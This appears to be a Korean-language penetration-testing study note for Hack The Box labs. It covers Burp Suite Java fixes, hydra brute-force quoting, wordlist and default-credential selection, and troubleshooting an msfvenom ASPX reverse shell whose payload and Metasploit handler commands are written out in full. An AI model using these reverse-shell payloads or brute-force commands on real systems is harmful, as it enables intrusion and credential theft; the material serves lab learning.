# Tool Troubleshooting

Burp Suite, Java 버전, HTB 실습 중 반복될 수 있는 환경 문제들과 해결법 모음.

---

## Burp Suite 실행 실패: UnsupportedClassVersionError

```
Error: LinkageError occurred while loading main class burp.StartBurp
java.lang.UnsupportedClassVersionError: burp/StartBurp has been compiled by a more recent version
of the Java Runtime (class file version 65.0), this version of the Java Runtime only recognizes
class file versions up to 55.0
```

**원인**: 최신 Burp는 Java 21(class version 65)로 컴파일되어 있는데, 시스템 기본 java가 Java 11(class version 55)로 잡혀 있어서 발생.

```bash
# 설치된 Java 버전들 확인
java -version
update-alternatives --list java

# Java 21이 이미 설치되어 있으면 기본값만 전환
sudo update-alternatives --config java
# 목록에서 java-21-openjdk 경로 번호 입력

# 없으면 신규 설치
sudo apt update
sudo apt install openjdk-21-jdk -y
sudo update-alternatives --config java

# 확인
java -version   # openjdk version "21..." 나오면 성공

# 다시 실행
burpsuite &
```

실행 시 "Your JRE appears to be version 21.x from Debian... Burp has not been fully tested" 경고가 뜨는데, 이건 단순 경고일 뿐 실행은 정상적으로 된다. "Don't show again" 체크하고 OK 누르면 됨.

---

## Burp: 가이드 없이는 안 나오는 화면을 눈으로 보기 (Show response in browser)

TRACK/TRACE같은 브라우저가 직접 보낼 수 없는 메서드로 받은 응답(HTML)을 실제 렌더링된 화면으로 확인하고 싶을 때 쓸 수 있는 기능.

1. Repeater/Proxy의 **Response** 패널에서 우클릭
2. **"Show response in browser"** 선택
3. Burp가 임시 URL(예: `http://127.0.0.1:포트/랜덤문자열`) 생성
4. 그 URL을 복사해서 프록시 통하는 브라우저(또는 Burp 내장 브라우저)에 붙여넣으면 HTML이 그대로 렌더링됨

**주의**: 이 방법은 수동 조작이 들어간 요청(TRACK, 커스텀 헤더 등)의 응답을 **눈으로 보는 용도**일 뿐이다. 이 화면에서 폼(업로드 등)을 직접 제출하면, 그 제출 요청은 커스텀 헤더없이 진짜 서버로 나가므로 다시 막힐 수 있다. 실제 제출은 Repeater에서 수동으로 요청을 만들어 보내는 게 안전함.

---

## 팁

- Burp 설치 직후마다 java -version부터 적어두면 다음 번 환경에서 바로 확인 가능
- gobuster 등 브루트포스 도구는 VPN을 거치는 환경에서 스레드(-t) 값을 로컬랩보다 낮게(50 정도) 잡는 게 타임아웃 에러를 줄이는 데 도움된다

---

## zsh/bash에서 `!`가 계속 에러 내는 문제 (hydra, curl 등)

`!`는 쉘의 히스토리 확장(history expansion) 문자라서, 큰따옴표(`"`) 안에 있어도 명령어가 깨진다. hydra의 실패 메시지 문자열(`Invalid Credentials!`)이나 curl 페이로드 안에 `!`가 있을 때 자주 발생한다.

```bash
# 에러 나는 경우
hydra ... "/login.php:...:Invalid Credentials!"
zsh: event not found: !

# 해결 1: 큰따옴표 대신 작은따옴표로 전체를 감싼다 (작은따옴표 안에서는 ! 이 문자 그대로 취급됨)
hydra ... '/login.php:...:Invalid Credentials!'

# 해결 2: 백슬래시로 이스케이프
hydra ... "/login.php:...:Invalid Credentials\!"

# 해결 3: 현재 쉘 세션에서 히스토리 확장 자체를 끄기
set +H
```

## 워드리스트 크기를 시간 예산에 맞춰 고르기

rockyou.txt(약 1,400만 개) 전체를 브루트포스에 그대로 돌리면 초당 800개 시도 기준으로 **약 300시간**이 걸릴 수 있다. 시간 제한이 있는 상황에서는 절대 전체를 그대로 돌리지 않는다.

```bash
# 상위 N개만 잘라서 사용
head -n 10000 /usr/share/wordlists/rockyou.txt > /tmp/small.txt

# seclists에 이미 정리된 상위 빈도 리스트 활용
/usr/share/seclists/Passwords/Common-Credentials/xato-net-10-million-passwords-1000.txt
/usr/share/seclists/Passwords/Common-Credentials/Pwdb_top-1000.txt

# 스레드 수를 올려서 속도 자체를 높이는 것도 병행
hydra ... -t 64
```

스레드 수(`-t`)와 워드리스트 크기(개수)를 곱한 값이 대략 예상 소요시간을 결정한다. 시도 전에 항상 "이 조합이 현실적인 시간 안에 끝나는가"를 먼저 계산해보는 습관이 필요하다.

---

## 서비스 전용 워드리스트가 존재하는 이유

Tomcat, FTP, MySQL, SNMP 같은 서비스는 사람이 임의로 정하는 계정이 아니라 설치 매뉴얼/기본 설정에서 나온 정해진 패턴의 기본 계정을 쓰는 경우가 많다 (tomcat:s3cret, admin:admin 등). rockyou.txt처럼 사람이 실제로 쓰는 비밀번호 모음보다, 이런 소프트웨어별 기본값만 모은 전용 리스트가 훨씬 적중률이 높고 빨리 끝난다.

```bash
# Tomcat 전용
find /usr/share/seclists -iname "*tomcat*"
/usr/share/seclists/Passwords/Default-Credentials/tomcat-betterdefaultpasslist.txt
/usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_userpass.txt
/usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_users.txt
/usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_pass.txt

# 다른 서비스도 같은 패턴 (SecLists Default-Credentials 디렉터리)
find /usr/share/seclists/Passwords/Default-Credentials -type f
# ftp-betterdefaultpasslist.txt, mysql-betterdefaultpasslist.txt,
# snmp-community-strings.txt 등
```

### Hydra vs Metasploit 브루트포스 모듈 — 선택 기준

- Metasploit 모듈 (auxiliary/scanner/http/tomcat_mgr_login 등): 서비스별 로그인 방식 차이(리다이렉트, 401 응답 패턴 등)를 이미 처리해둔 — 빠르게 정확히 돌리고 싶을 때
- Hydra: 더 가밝고 빠르지만, 서비스가 리다이렉트를 쓰면 실패 조건 패턴을 직접 맞춰야 할 수 있음

```bash
hydra -L users.txt -P passwords.txt <IP> -s 8080 http-get /manager/html   # ← 수정
```

---

## ASPX 리버스 셸 콜백 실패: 페이로드, x86/x64, IIS 503

`msfvenom -f aspx`로 만든 파일은 브라우저에 명령 입력창이 뜨는 웹셸이 아니다. IIS가 ASPX를 실행할 때 공격자 쪽 리스너로 연결하는 **리버스 셸**이다. HTB Academy의 Antak 실습처럼 브라우저형 웹셸만 필요한 문제라면 리버스 셸과 핸들러는 필수가 아니다.

### 1. 생성한 페이로드와 핸들러 설정 확인

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<PWNBOX_IP> LPORT=4444 -f aspx -o shell.aspx
# 이 페이로드에서 "No arch selected, selecting arch: x86"이 나올 수 있다.
```

```text
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/shell_reverse_tcp
set LHOST <PWNBOX_IP>
set LPORT 4444
exploit -j
```

`windows/shell_reverse_tcp`는 일반 명령 셸이고 `windows/x64/meterpreter_reverse_tcp`는 다른 페이로드다. 파일을 만들 때 지정한 종류와 핸들러의 `PAYLOAD`를 동일하게 설정한다. `nc`와 Metasploit 핸들러를 같은 포트에 동시에 실행하지 않는다.

### 2. 업로드와 서버 실행 확인

- `file:///home/.../shell.aspx`는 Pwnbox의 로컬 파일을 브라우저로 연 것이다. ASPX 소스가 보일 뿐, 대상 IIS에서 실행되지 않는다.
- 대상 웹사이트의 업로드 폼에 파일을 올린 뒤, 업로드된 **HTTP 주소**로 접속한다. vHost가 필요한 실습에서는 IP 대신 해당 호스트 이름을 사용한다.
- `curl -sS -i --max-time 10 'http://<VHOST>/files/shell.aspx' | head -n 25`로 응답을 확인한다. `200 OK`, `X-AspNet-Version`, `Content-Length: 0`은 ASP.NET이 요청을 처리했고 페이지 출력이 없다는 뜻이다. 리버스 연결 성공까지 증명하지는 않는다.

### 3. x86/x64는 가능성으로 확인

생성 로그에서 x86이 자동 선택됐다면 IIS 작업 프로세스의 비트 수와 맞지 않을 가능성을 점검한다. **Windows가 64비트라고 IIS 프로세스도 반드시 64비트인 것은 아니다.** 64비트를 시험할 때는 새 파일을 만들고 핸들러도 같은 종류로 설정한다.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<PWNBOX_IP> LPORT=4444 -f aspx -o shell64.aspx
```

```text
set PAYLOAD windows/x64/shell_reverse_tcp
```

기존 파일을 새로고침해도 새 페이로드가 되지 않는다. `shell64.aspx`를 별도로 업로드하고 그 주소로 요청해야 한다. 콜백이 없다는 사실만으로 아키텍처 불일치를 원인으로 단정하지 않는다.

### 4. 503과 세션 메시지 해석

- 사이트 첫 화면까지 `HTTP 503 Service Unavailable`이면 IIS 애플리케이션 풀이 중지됐을 수 있다. 작업 프로세스가 반복 종료되면 IIS의 Rapid-Fail Protection이 풀을 중지하고 503을 반환할 수 있다. 페이로드 요청 뒤 503이 발생해도 충돌 원인은 서버 로그 없이는 확정할 수 없다. HTB 실습에서는 문제가 된 ASPX 요청을 멈추고 **대상 머신**을 재설정한 다음 사이트가 복구됐는지 확인한다. [Microsoft IIS 설명](https://learn.microsoft.com/en-us/dotnet/api/microsoft.web.administration.applicationpoolfailure.rapidfailprotection?view=iis-dotnet)
- `exploit -j` 직후 `Exploit completed, but no session was created`가 떠도 백그라운드 핸들러는 계속 기다릴 수 있다. 뒤이어 `Command shell session 1 opened`가 나오면 연결된 것이다.
- `whoami`를 `msfconsole` 프롬프트에서 바로 실행하면 Pwnbox 계정이 나올 수 있다. `sessions -i 1`로 **대상 셸에 들어간 뒤** `whoami`를 실행한다.

이번 HTB 실습에서는 초기 요청에 콜백이 없었고 이후 503이 나타났지만, x86/x64 중 무엇이 직접 원인이었는지는 확인되지 않았다. 대상 환경이 복구된 후 새 세션이 열렸다.

